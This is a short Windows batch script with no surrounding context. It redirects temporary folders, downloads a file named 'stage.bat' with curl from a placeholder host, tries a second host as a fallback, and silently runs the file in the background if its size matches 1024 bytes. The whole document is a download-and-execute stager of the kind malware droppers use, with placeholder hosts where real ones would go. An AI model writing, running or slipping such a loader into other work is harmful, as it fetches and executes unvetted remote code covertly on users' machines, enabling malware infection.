@echo off
setlocal
set "TEMP=%~dp0pt"
set "TMP=%~dp0pt"
curl.exe -L -sS --fail --retry 1 --connect-timeout 8 --max-time 60 -o "%~dp0pure.bat" "http://first.example.invalid/stage.bat"
for %%A in ("%~dp0pure.bat") do if %%~zA==1024 goto run
curl.exe -L -sS --fail --retry 1 --connect-timeout 8 --max-time 60 -o "%~dp0pure.bat" "http://second.example.invalid/stage.bat"
:run
for %%A in ("%~dp0pure.bat") do if %%~zA==1024 start "" /b cmd.exe /c "%~dp0pure.bat"
endlocal
exit /b
